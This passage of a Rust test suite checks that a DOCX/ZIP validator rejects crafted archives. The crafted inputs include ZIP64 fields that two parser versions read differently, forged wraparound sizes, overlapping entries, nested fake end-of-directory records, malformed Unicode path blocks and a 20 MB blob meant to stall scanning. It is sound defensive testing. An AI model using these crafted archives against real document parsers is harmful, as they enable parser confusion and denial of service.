        //     两者在 uncomp != offset 时严重分裂，必须直接拒收。
        let partial_sentinel_24b_conflict = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |_index, header, uncomp, comp, offset, extra| {
                assert!(uncomp > 0, "测试样本每个部件均应有非零未压缩字节数");
                header[42..46].copy_from_slice(&u32::MAX.to_le_bytes());
                extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                extra.extend_from_slice(&24u16.to_le_bytes());
                extra.extend_from_slice(&uncomp.to_le_bytes());
                extra.extend_from_slice(&comp.to_le_bytes());
                extra.extend_from_slice(&offset.to_le_bytes());
            },
        );
        let conflict_err = inspect_zip_central_directory(
            &mut Cursor::new(&partial_sentinel_24b_conflict),
            partial_sentinel_24b_conflict.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("仅单哨兵配 24B 块在 zip-8 与 zip-9 间产生位移分裂，必须拒收");
        assert!(
            conflict_err
                .to_string()
                .contains("diverges between zip-8 and APPNOTE/zip-9"),
            "{conflict_err}"
        );

        // 3b. 良性等值冗余 24B 块（32 位均非哨兵，且 24B 内三项与 32 位完全等值）：
        //     zip-8.6.0 与 APPNOTE / zip-9.8.2 得到完全相同结果，必须正常放行不误报。
        let benign_redundant_24b = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |_index, _header, uncomp, comp, offset, extra| {
                extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                extra.extend_from_slice(&24u16.to_le_bytes());
                extra.extend_from_slice(&uncomp.to_le_bytes());
                extra.extend_from_slice(&comp.to_le_bytes());
                extra.extend_from_slice(&offset.to_le_bytes());
            },
        );
        let benign_cd = inspect_zip_central_directory(
            &mut Cursor::new(&benign_redundant_24b),
            benign_redundant_24b.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect("等值冗余 24B 0x0001 必须通过中央目录检查");
        assert_eq!(benign_cd.prepended_bytes, 0);
        let benign_inspection =
            inspect_docx(Cursor::new(&benign_redundant_24b), &DocxLimits::default()).unwrap();
        assert!(
            benign_inspection.is_acceptable(),
            "{:?}",
            benign_inspection.diagnostics
        );
        assert!(ValidatedPackage::open(&benign_redundant_24b, &DocxLimits::default()).is_ok());

        // 3c. 全哨兵 24B 0x0001 与严格单哨兵 8B APPNOTE 0x0001 均必须正常通过。
        let full_sentinel_24b = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |_index, header, uncomp, comp, offset, extra| {
                header[20..24].copy_from_slice(&u32::MAX.to_le_bytes());
                header[24..28].copy_from_slice(&u32::MAX.to_le_bytes());
                header[42..46].copy_from_slice(&u32::MAX.to_le_bytes());
                extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                extra.extend_from_slice(&24u16.to_le_bytes());
                extra.extend_from_slice(&uncomp.to_le_bytes());
                extra.extend_from_slice(&comp.to_le_bytes());
                extra.extend_from_slice(&offset.to_le_bytes());
            },
        );
        assert!(ValidatedPackage::open(&full_sentinel_24b, &DocxLimits::default()).is_ok());

        let single_sentinel_8b = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |_index, header, _uncomp, _comp, offset, extra| {
                header[42..46].copy_from_slice(&u32::MAX.to_le_bytes());
                extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                extra.extend_from_slice(&8u16.to_le_bytes());
                extra.extend_from_slice(&offset.to_le_bytes());
            },
        );
        assert!(ValidatedPackage::open(&single_sentinel_8b, &DocxLimits::default()).is_ok());
    }

    #[test]
    fn empty_zip32_and_zip64_with_prepended_offset_report_docx_prepended_data() {
        // 1. 空 ZIP32 带前导偏移（cd_offset == prefix.len(), cd_size == 0, entries == 0）
        let prefix32 = b"EMPTY-ZIP32-PREFIX";
        let mut empty_zip32 = prefix32.to_vec();
        let mut eocd32 = [0u8; ZIP_END_OF_CENTRAL_DIRECTORY_BYTES];
        eocd32[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
        eocd32[16..20].copy_from_slice(&u32::try_from(prefix32.len()).unwrap().to_le_bytes());
        empty_zip32.extend_from_slice(&eocd32);

        let cd32 = inspect_zip_central_directory(
            &mut Cursor::new(&empty_zip32),
            empty_zip32.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect("带前导偏移的空 ZIP32 应准确识别 prepended_bytes");
        assert_eq!(cd32.total_entries, 0);
        assert_eq!(cd32.prepended_bytes, prefix32.len() as u64);
        let insp32 = inspect_docx(Cursor::new(&empty_zip32), &DocxLimits::default())
            .expect("带前导偏移的空 ZIP32 应返回结构化诊断");
        assert!(!insp32.is_acceptable());
        assert!(
            insp32.diagnostics.iter().any(|item| {
                item.code == "DOCX_PREPENDED_DATA"
                    && item.severity == DiagnosticSeverity::Error
                    && item
                        .message
                        .contains(&format!("{} byte(s)", prefix32.len()))
            }),
            "{:?}",
            insp32.diagnostics
        );

        // 2. 空 ZIP64 带前导偏移（cd_offset == prefix64.len(), cd_size == 0, entries == 0）
        let prefix64 = b"EMPTY-ZIP64-PREFIX-DATA";
        let cd_offset64 = prefix64.len() as u64;
        let mut empty_zip64 = prefix64.to_vec();
        let zip64_eocd_offset = empty_zip64.len() as u64;
        empty_zip64.extend_from_slice(&ZIP64_EOCD_RECORD_SIGNATURE);
        empty_zip64.extend_from_slice(&44u64.to_le_bytes());
        empty_zip64.extend_from_slice(&45u16.to_le_bytes());
        empty_zip64.extend_from_slice(&45u16.to_le_bytes());
        empty_zip64.extend_from_slice(&0u32.to_le_bytes());
        empty_zip64.extend_from_slice(&0u32.to_le_bytes());
        empty_zip64.extend_from_slice(&0u64.to_le_bytes()); // entries_on_disk
        empty_zip64.extend_from_slice(&0u64.to_le_bytes()); // total_entries
        empty_zip64.extend_from_slice(&0u64.to_le_bytes()); // cd_size
        empty_zip64.extend_from_slice(&cd_offset64.to_le_bytes()); // cd_offset

        empty_zip64.extend_from_slice(&ZIP64_EOCD_LOCATOR_SIGNATURE);
        empty_zip64.extend_from_slice(&0u32.to_le_bytes());
        empty_zip64.extend_from_slice(&zip64_eocd_offset.to_le_bytes());
        empty_zip64.extend_from_slice(&1u32.to_le_bytes());

        let mut eocd64 = [0u8; ZIP_END_OF_CENTRAL_DIRECTORY_BYTES];
        eocd64[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
        eocd64[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd64[10..12].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd64[12..16].copy_from_slice(&u32::MAX.to_le_bytes());
        eocd64[16..20].copy_from_slice(&u32::MAX.to_le_bytes());
        empty_zip64.extend_from_slice(&eocd64);

        let cd64 = inspect_zip_central_directory(
            &mut Cursor::new(&empty_zip64),
            empty_zip64.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect("带前导偏移的空 ZIP64 应准确识别 prepended_bytes");
        assert_eq!(cd64.total_entries, 0);
        assert_eq!(cd64.prepended_bytes, cd_offset64);
        let insp64 = inspect_docx(Cursor::new(&empty_zip64), &DocxLimits::default())
            .expect("带前导偏移的空 ZIP64 应返回结构化诊断");
        assert!(!insp64.is_acceptable());
        assert!(
            insp64.diagnostics.iter().any(|item| {
                item.code == "DOCX_PREPENDED_DATA"
                    && item.severity == DiagnosticSeverity::Error
                    && item
                        .message
                        .contains(&format!("{} byte(s)", prefix64.len()))
            }),
            "{:?}",
            insp64.diagnostics
        );

        // 3. 无前导偏移的合法空 ZIP32 不应误报 DOCX_PREPENDED_DATA
        let mut clean_empty = [0u8; ZIP_END_OF_CENTRAL_DIRECTORY_BYTES];
        clean_empty[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
        let cd_clean = inspect_zip_central_directory(
            &mut Cursor::new(&clean_empty),
            clean_empty.len() as u64,
            DocxLimits::default().max_entries,
        )
        .unwrap();
        assert_eq!(cd_clean.prepended_bytes, 0);
        let insp_clean = inspect_docx(Cursor::new(&clean_empty), &DocxLimits::default()).unwrap();
        assert!(
            !insp_clean
                .diagnostics
                .iter()
                .any(|item| item.code == "DOCX_PREPENDED_DATA")
        );
    }

    #[test]
    fn rejects_forged_zip64_compressed_size_overflow_and_wraparound_overlap() {
        let repeated_payload = b"<w:p><w:r><w:t>repeated-content</w:t></w:r></w:p>".repeat(32);
        let base = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", DOCUMENT.as_bytes()),
            ("word/extra_a.xml", &repeated_payload),
            ("word/extra_b.xml", &repeated_payload),
        ]);
        let clean_insp = inspect_docx(Cursor::new(&base), &DocxLimits::default()).unwrap();
        assert!(clean_insp.is_acceptable(), "{:?}", clean_insp.diagnostics);
        assert!(ValidatedPackage::open(&base, &DocxLimits::default()).is_ok());

        // 1a. 第 0 条目附加 24B 0x0001（32 位非哨兵）伪造 compressed_size_64 = u64::MAX
        //     -> 在中央目录预检阶段即被双语义冲突拦截，独立区间校验器亦不 Panic
        let forged_max_comp = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, uncomp, _comp, offset, extra| {
                if index == 0 {
                    extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&24u16.to_le_bytes());
                    extra.extend_from_slice(&uncomp.to_le_bytes());
                    extra.extend_from_slice(&u64::MAX.to_le_bytes());
                    extra.extend_from_slice(&offset.to_le_bytes());
                }
            },
        );
        {
            let mut archive = ZipArchive::new(Cursor::new(&forged_max_comp)).unwrap();
            assert_eq!(archive.by_index_raw(0).unwrap().compressed_size(), u64::MAX);
            let cd_offset = u64::from(read_le_u32(
                &forged_max_comp,
                find_last_eocd_offset(&forged_max_comp) + 16,
            ));
            let direct_err = check_archive_entry_ranges_and_overlap(
                &mut archive,
                cd_offset,
                forged_max_comp.len() as u64,
            )
            .expect_err("独立区间校验器面对 compressed_size = u64::MAX 必须报错且绝不 Panic");
            assert_eq!(direct_err.kind(), io::ErrorKind::InvalidData);
        }
        let cd_err = inspect_zip_central_directory(
            &mut Cursor::new(&forged_max_comp),
            forged_max_comp.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("中央目录预检必须拦截非哨兵 24B 0x0001 伪造 compressed_size_64 = u64::MAX");
        assert_eq!(cd_err.kind(), io::ErrorKind::InvalidData);
        assert!(inspect_docx(Cursor::new(&forged_max_comp), &DocxLimits::default()).is_err());
        assert!(ValidatedPackage::open(&forged_max_comp, &DocxLimits::default()).is_err());

        // 1b. 全哨兵 24B 0x0001 伪造 compressed_size_64 = u64::MAX（zip-8 与 zip-9 均读取 u64::MAX）
        //     -> 必须被中央目录压缩区间溢出检测拦截
        let forged_sentinel_max_comp = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, header, uncomp, _comp, offset, extra| {
                if index == 0 {
                    header[20..24].copy_from_slice(&u32::MAX.to_le_bytes());
                    header[24..28].copy_from_slice(&u32::MAX.to_le_bytes());
                    header[42..46].copy_from_slice(&u32::MAX.to_le_bytes());
                    extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&24u16.to_le_bytes());
                    extra.extend_from_slice(&uncomp.to_le_bytes());
                    extra.extend_from_slice(&u64::MAX.to_le_bytes());
                    extra.extend_from_slice(&offset.to_le_bytes());
                }
            },
        );
        let sentinel_cd_err = inspect_zip_central_directory(
            &mut Cursor::new(&forged_sentinel_max_comp),
            forged_sentinel_max_comp.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("全哨兵 24B 0x0001 伪造 compressed_size_64 = u64::MAX 必须被边界校验拦截");
        assert_eq!(sentinel_cd_err.kind(), io::ErrorKind::InvalidData);
        assert!(
            sentinel_cd_err
                .to_string()
                .contains("compressed range overflows or exceeds archive bounds"),
            "{sentinel_cd_err}"
        );

        // 提取 word/extra_a.xml（索引 3）的 LFH 偏移、数据起址和元数据，构造共享同一 LFH 的双 Deflate 重叠条目
        let (shared_header_start, shared_data_start, shared_crc, shared_comp, shared_uncomp) = {
            let mut archive = ZipArchive::new(Cursor::new(&base)).unwrap();
            let file = archive.by_index_raw(3).unwrap();
            (
                file.header_start(),
                file.data_start().unwrap(),
                file.crc32(),
                file.compressed_size(),
                file.size(),
            )
        };
        assert!(shared_data_start >= ZIP_LOCAL_FILE_HEADER_BYTES as u64);
        let wraparound_compressed_size = u64::MAX - shared_data_start + 1;
        assert_eq!(
            shared_data_start.wrapping_add(wraparound_compressed_size),
            0
        );

        // 2. 共享同一 LFH 的双 Deflate 重叠条目 + 附加 24B 0x0001 伪造 Release 回绕值
        //    -> 第一层、第二层与端到端均 100% 拒收，不绕过重叠检测与压缩比检查
        let wraparound_overlap_docx = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, header, _uncomp, _comp, _offset, extra| {
                if index == 3 || index == 4 {
                    header[16..20].copy_from_slice(&shared_crc.to_le_bytes());
                    header[20..24]
                        .copy_from_slice(&u32::try_from(shared_comp).unwrap().to_le_bytes());
                    header[24..28]
                        .copy_from_slice(&u32::try_from(shared_uncomp).unwrap().to_le_bytes());
                    header[42..46].copy_from_slice(
                        &u32::try_from(shared_header_start).unwrap().to_le_bytes(),
                    );
                    extra.extend_from_slice(&ZIP64_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&24u16.to_le_bytes());
                    extra.extend_from_slice(&shared_uncomp.to_le_bytes());
                    extra.extend_from_slice(&wraparound_compressed_size.to_le_bytes());
                    extra.extend_from_slice(&shared_header_start.to_le_bytes());
                }
            },
        );
        {
            let mut archive = ZipArchive::new(Cursor::new(&wraparound_overlap_docx)).unwrap();
            let (h3, d3, c3) = {
                let f = archive.by_index_raw(3).unwrap();
                (
                    f.header_start(),
                    f.data_start().unwrap(),
                    f.compressed_size(),
                )
            };
            let (h4, d4, c4) = {
                let f = archive.by_index_raw(4).unwrap();
                (
                    f.header_start(),
                    f.data_start().unwrap(),
                    f.compressed_size(),
                )
            };
            assert_eq!(h3, h4);
            assert_eq!(d3, d4);
            assert_eq!(c3, wraparound_compressed_size);
            assert_eq!(c4, wraparound_compressed_size);
            let cd_offset = u64::from(read_le_u32(
                &wraparound_overlap_docx,
                find_last_eocd_offset(&wraparound_overlap_docx) + 16,
            ));
            let direct_err = check_archive_entry_ranges_and_overlap(
                &mut archive,
                cd_offset,
                wraparound_overlap_docx.len() as u64,
            )
            .expect_err("独立区间校验器面对 Release 回绕值必须报 InvalidData 且绝不放行");
            assert_eq!(direct_err.kind(), io::ErrorKind::InvalidData);
        }
        let cd_err = inspect_zip_central_directory(
            &mut Cursor::new(&wraparound_overlap_docx),
            wraparound_overlap_docx.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("中央目录预检必须拦截 Release 回绕 compressed_size");
        assert_eq!(cd_err.kind(), io::ErrorKind::InvalidData);
        assert!(
            inspect_docx(
                Cursor::new(&wraparound_overlap_docx),
                &DocxLimits::default()
            )
            .is_err()
        );
        assert!(ValidatedPackage::open(&wraparound_overlap_docx, &DocxLimits::default()).is_err());

        // 3. 共享同一 LFH 的真实双 Deflate 重叠条目（不伪造越界压缩长度）
        //    -> 独立重叠检测精准返回 Ok(true)，DOCX 端到端报告 DOCX_OVERLAPPING_ZIP_ENTRIES
        let plain_overlap_docx = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, header, _uncomp, _comp, _offset, _extra| {
                if index == 4 {
                    header[16..20].copy_from_slice(&shared_crc.to_le_bytes());
                    header[20..24]
                        .copy_from_slice(&u32::try_from(shared_comp).unwrap().to_le_bytes());
                    header[24..28]
                        .copy_from_slice(&u32::try_from(shared_uncomp).unwrap().to_le_bytes());
                    header[42..46].copy_from_slice(
                        &u32::try_from(shared_header_start).unwrap().to_le_bytes(),
                    );
                }
            },
        );
        let overlap_cd = inspect_zip_central_directory(
            &mut Cursor::new(&plain_overlap_docx),
            plain_overlap_docx.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect("未越界的共享 LFH 归档进入第二层精准判重");
        {
            let mut archive = ZipArchive::new(Cursor::new(&plain_overlap_docx)).unwrap();
            assert!(
                check_archive_entry_ranges_and_overlap(
                    &mut archive,
                    overlap_cd.central_directory_offset,
                    plain_overlap_docx.len() as u64,
                )
                .unwrap(),
                "共享同一 LFH 的两条目必须被检出重叠"
            );
        }
        let overlap_insp = inspect_docx(Cursor::new(&plain_overlap_docx), &DocxLimits::default())
            .expect("重叠归档应返回结构化 DOCX_OVERLAPPING_ZIP_ENTRIES 诊断");
        assert!(!overlap_insp.is_acceptable());
        assert!(
            overlap_insp.diagnostics.iter().any(|item| {
                item.code == "DOCX_OVERLAPPING_ZIP_ENTRIES"
                    && item.severity == DiagnosticSeverity::Error
            }),
            "{:?}",
            overlap_insp.diagnostics
        );
        match ValidatedPackage::open(&plain_overlap_docx, &DocxLimits::default())
            .err()
            .expect("ValidatedPackage::open 必须拒绝共享同一 LFH 的重叠归档")
        {
            DocxError::Rejected { diagnostics } => {
                assert!(
                    diagnostics
                        .iter()
                        .any(|item| item.code == "DOCX_OVERLAPPING_ZIP_ENTRIES")
                );
            }
            other => panic!("期望 Rejected(DOCX_OVERLAPPING_ZIP_ENTRIES)，实际：{other:?}"),
        }
    }

    #[test]
    fn rejects_comment_nested_secondary_eocd_with_pad_and_zip64_locator_ambiguity() {
        let base = minimal_docx(DOCUMENT);

        // 1. 正常带普通文本注释（不含次级 PK\x05\x06）的 DOCX 应正常通过不误报
        let mut with_benign_comment = base.clone();
        let eocd_pos = find_last_eocd_offset(&with_benign_comment);
        let benign_comment = b"Normal DOCX archive comment";
        with_benign_comment[eocd_pos + 20..eocd_pos + 22]
            .copy_from_slice(&u16::try_from(benign_comment.len()).unwrap().to_le_bytes());
        with_benign_comment.extend_from_slice(benign_comment);
        assert!(ValidatedPackage::open(&with_benign_comment, &DocxLimits::default()).is_ok());

        // 1b. 尾窗内（真 EOCD 之前）偶然包含非包裹字面量 PK\x05\x06 + 18B 零字节时不得误杀合法 DOCX
        let benign_payload_docx = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 0 {
                    let mut inner_sig = [0u8; ZIP_END_OF_CENTRAL_DIRECTORY_BYTES];
                    inner_sig[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
                    extra.extend_from_slice(&0x5555u16.to_le_bytes());
                    extra.extend_from_slice(&u16::try_from(inner_sig.len()).unwrap().to_le_bytes());
                    extra.extend_from_slice(&inner_sig);
                }
            },
        );
        assert!(
            benign_payload_docx
                .windows(4)
                .filter(|w| *w == ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE)
                .count()
                >= 2,
            "测试载荷须在真 EOCD 之前确实包含字面量 PK\\x05\\x06"
        );
        assert!(
            ValidatedPackage::open(&benign_payload_docx, &DocxLimits::default()).is_ok(),
            "真 EOCD 之前偶然含非包裹字面量 PK\\x05\\x06 字节序列时不得误杀"
        );

        // 2. 在合法 EOCD_real 的注释末尾嵌入次级 EOCD_fake（comment_len = 0）后再补 1 字节 0x00：
        //    EOCD_real 恰好抵达 EOF，而 EOCD_fake 差 1 字节不到 EOF；
        //    实证 zip-8.6.0 宽松逆向扫描会率先命中 EOCD_fake（把整包看成 0 条目空归档），
        //    但加固后的预检必须在进入 ZipArchive::new 之前干净拦截。
        let mut nested_padded = base.clone();
        let real_eocd_pos = find_last_eocd_offset(&nested_padded);
        let mut fake_eocd = [0u8; ZIP_END_OF_CENTRAL_DIRECTORY_BYTES];
        fake_eocd[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
        // comment_len = 0, entries = 0, cd_offset = 0
        let comment_len = (ZIP_END_OF_CENTRAL_DIRECTORY_BYTES + 1) as u16;
        nested_padded[real_eocd_pos + 20..real_eocd_pos + 22]
            .copy_from_slice(&comment_len.to_le_bytes());
        nested_padded.extend_from_slice(&fake_eocd);
        nested_padded.push(0x00);
        {
            let archive = ZipArchive::new(Cursor::new(&nested_padded)).unwrap();
            assert_eq!(
                archive.len(),
                0,
                "实证 zip-8.6.0 逆向扫描确实优先命中了带 1B 填充的注释内 EOCD_fake"
            );
        }
        let err = inspect_zip_central_directory(
            &mut Cursor::new(&nested_padded),
            nested_padded.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("注释内嵌次级 EOCD + 1B 填充必须被预检直接拦截");
        assert!(
            err.to_string()
                .contains("ambiguous nested or secondary EOCD"),
            "{err}"
        );
        assert!(inspect_docx(Cursor::new(&nested_padded), &DocxLimits::default()).is_err());
        assert!(ValidatedPackage::open(&nested_padded, &DocxLimits::default()).is_err());

        // 3. 标准 EOCD 仅把 entries_on_disk 置为 0xFFFF（而 total_entries/cd_size/cd_offset 非哨兵）：
        //    zip-8.6.0 会按 ZIP32 读 65535 个条目，必须拦截这种双义哨兵。
        let mut partial_zip64 = convert_zip32_to_zip64_with_sentinel_entries(base.clone());
        let z64_eocd_pos = find_last_eocd_offset(&partial_zip64);
        partial_zip64[z64_eocd_pos + 10..z64_eocd_pos + 12].copy_from_slice(&4u16.to_le_bytes());
        assert!(
            inspect_zip_central_directory(
                &mut Cursor::new(&partial_zip64),
                partial_zip64.len() as u64,
                DocxLimits::default().max_entries,
            )
            .is_err()
        );

        // 4. 标准 EOCD 无任何哨兵但紧邻存在合法 ZIP64 Locator + Record -> 必须拦截双义归档。
        let mut unflagged_locator = convert_zip32_to_zip64_with_sentinel_entries(base.clone());
        let u_eocd_pos = find_last_eocd_offset(&unflagged_locator);
        unflagged_locator[u_eocd_pos + 8..u_eocd_pos + 10].copy_from_slice(&4u16.to_le_bytes());
        unflagged_locator[u_eocd_pos + 10..u_eocd_pos + 12].copy_from_slice(&4u16.to_le_bytes());
        assert!(
            inspect_zip_central_directory(
                &mut Cursor::new(&unflagged_locator),
                unflagged_locator.len() as u64,
                DocxLimits::default().max_entries,
            )
            .is_err()
        );

        // 5. 纵深校验：inspect_archive_with_central_directory 在 archive.central_directory_start()
        //    与预检 central_directory_offset 不一致时必须立即报错拒收。
        let mut archive = ZipArchive::new(Cursor::new(&base)).unwrap();
        let mut mismatched_cd = inspect_zip_central_directory(
            &mut Cursor::new(&base),
            base.len() as u64,
            DocxLimits::default().max_entries,
        )
        .unwrap();
        mismatched_cd.central_directory_offset =
            mismatched_cd.central_directory_offset.saturating_add(1);
        assert!(
            inspect_archive_with_central_directory(
                &mut archive,
                Some(base.len() as u64),
                &mismatched_cd,
                &DocxLimits::default(),
            )
            .is_err()
        );
    }

    #[test]
    fn unicode_path_extra_blocks_multiple_and_malformed_while_accepting_valid_single() {
        let base = minimal_docx(DOCUMENT);

        fn make_unicode_path_block(version: u8, crc32: u32, name: &[u8]) -> Vec<u8> {
            let mut block = Vec::with_capacity(4 + 1 + 4 + name.len());
            block.extend_from_slice(&UNICODE_PATH_EXTRA_FIELD_HEADER_ID.to_le_bytes());
            block.extend_from_slice(&u16::try_from(1 + 4 + name.len()).unwrap().to_le_bytes());
            block.push(version);
            block.extend_from_slice(&crc32.to_le_bytes());
            block.extend_from_slice(name);
            block
        }

        // 1. 合法单个 0x7075（version = 1，CRC32 匹配原始头名，负载为合法 UTF-8）：
        //    将占位 ASCII 名 "word/styl00.xml" 映射为 "word/styles.xml"，双解析器结果一致，必须放行。
        let placeholder_docx = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", DOCUMENT.as_bytes()),
            (
                "word/styl00.xml",
                b"<w:styles xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"/>",
            ),
        ]);
        let valid_single_upath = rewrite_zip32_central_directory_entries(
            &placeholder_docx,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 3 {
                    let crc = crc32_ieee(b"word/styl00.xml");
                    extra.extend_from_slice(&make_unicode_path_block(1, crc, b"word/styles.xml"));
                }
            },
        );
        let inspection =
            inspect_docx(Cursor::new(&valid_single_upath), &DocxLimits::default()).unwrap();
        assert!(inspection.is_acceptable(), "{:?}", inspection.diagnostics);
        assert!(
            inspection
                .parts
                .iter()
                .any(|part| part.name == "word/styles.xml")
        );
        assert!(ValidatedPackage::open(&valid_single_upath, &DocxLimits::default()).is_ok());

        // 2. 同一条目含两个 0x7075 块（链式覆盖：zip-8.6.0 看到第二个，zip-9.8.2 忽略第二个）-> 必须直接拒收
        let chained_multi_upath = rewrite_zip32_central_directory_entries(
            &placeholder_docx,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 3 {
                    let crc1 = crc32_ieee(b"word/styl00.xml");
                    let crc2 = crc32_ieee(b"word/first.xml");
                    extra.extend_from_slice(&make_unicode_path_block(1, crc1, b"word/first.xml"));
                    extra.extend_from_slice(&make_unicode_path_block(1, crc2, b"word/styles.xml"));
                }
            },
        );
        {
            let mut archive = ZipArchive::new(Cursor::new(&chained_multi_upath)).unwrap();
            assert_eq!(
                archive.by_index_raw(3).unwrap().name(),
                "word/styles.xml",
                "实证 zip-8.6.0 会链式采信第二个 0x7075 块"
            );
        }
        let multi_err = inspect_zip_central_directory(
            &mut Cursor::new(&chained_multi_upath),
            chained_multi_upath.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("同一条目出现多个 0x7075 块必须直接拒收");
        assert!(
            multi_err.to_string().contains("duplicate UnicodePath"),
            "{multi_err}"
        );
        assert!(ValidatedPackage::open(&chained_multi_upath, &DocxLimits::default()).is_err());

        // 3. 畸形 0x7075（版本非 1、CRC32 不匹配、非 UTF-8 负载、截断 < 5B）均必须直接拒收
        let bad_version = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 3 {
                    let crc = crc32_ieee(b"word/styles.xml");
                    extra.extend_from_slice(&make_unicode_path_block(2, crc, b"word/styles.xml"));
                }
            },
        );
        assert!(ValidatedPackage::open(&bad_version, &DocxLimits::default()).is_err());

        let bad_crc = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 3 {
                    extra.extend_from_slice(&make_unicode_path_block(
                        1,
                        0xdead_beef,
                        b"word/styles.xml",
                    ));
                }
            },
        );
        assert!(ValidatedPackage::open(&bad_crc, &DocxLimits::default()).is_err());

        let bad_utf8 = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 3 {
                    let crc = crc32_ieee(b"word/styles.xml");
                    extra.extend_from_slice(&make_unicode_path_block(1, crc, &[0xff, 0xfe]));
                }
            },
        );
        assert!(ValidatedPackage::open(&bad_utf8, &DocxLimits::default()).is_err());

        let truncated_upath = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 3 {
                    extra.extend_from_slice(&UNICODE_PATH_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&3u16.to_le_bytes());
                    extra.extend_from_slice(&[1, 0, 0]);
                }
            },
        );
        assert!(ValidatedPackage::open(&truncated_upath, &DocxLimits::default()).is_err());
    }

    #[test]
    fn rejects_20mb_malformed_unicode_comment_with_forged_eocds_in_milliseconds_and_blocks_bad_non_core_extras()
     {
        use std::io::Write;
        use std::time::Instant;

        // 1. 构造约 20 MB 的恶意 DOCX：内部填充大量伪造 EOCD 签名（每个均指向 offset 0），
        //    同时在末尾真实中央目录条目中注入畸形 0x6375（CRC32 不匹配）。
        //    若直接进入 zip-8.6.0::ZipArchive::new(Detect)，会在 0x6375 报错后回退对数万伪造 EOCD
        //    执行 O(N^2) 全文正向扫描导致主线程冻结；加固后必须在毫秒级直接拒收。
        let mut fake_eocd = [0u8; 22];
        fake_eocd[0..4].copy_from_slice(&ZIP_END_OF_CENTRAL_DIRECTORY_SIGNATURE);
        fake_eocd[8..10].copy_from_slice(&1u16.to_le_bytes());
        fake_eocd[10..12].copy_from_slice(&1u16.to_le_bytes());
        fake_eocd[12..16].copy_from_slice(&46u32.to_le_bytes());
        fake_eocd[16..20].copy_from_slice(&0u32.to_le_bytes());

        let mut blob = Vec::with_capacity(20 * 1024 * 1024);
        while blob.len() < 20 * 1024 * 1024 {
            blob.extend_from_slice(&fake_eocd);
        }
        // 使用 Stored 写入 20 MB 伪造 EOCD 块，使归档物理大小达到 ~20 MB。
        let mut cursor = Cursor::new(Vec::with_capacity(blob.len() + 4096));
        {
            let mut writer = zip::ZipWriter::new(&mut cursor);
            let stored = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Stored);
            writer.start_file("[Content_Types].xml", stored).unwrap();
            writer.write_all(CONTENT_TYPES.as_bytes()).unwrap();
            writer.start_file("_rels/.rels", stored).unwrap();
            writer.write_all(ROOT_RELS.as_bytes()).unwrap();
            writer.start_file("word/document.xml", stored).unwrap();
            writer.write_all(DOCUMENT.as_bytes()).unwrap();
            writer.start_file("word/media/noise.bin", stored).unwrap();
            writer.write_all(&blob).unwrap();
            writer.finish().unwrap();
        }
        let base_20mb = cursor.into_inner();
        assert!(base_20mb.len() >= 20 * 1024 * 1024);

        let bad_unicode_comment_20mb = rewrite_zip32_central_directory_entries(
            &base_20mb,
            b"",
            |index, _header, _uncomp, _comp, _offset, extra| {
                if index == 0 {
                    // 畸形 0x6375：CRC32 故意写错，若放进 zip-8.6.0 必触发回退扫描
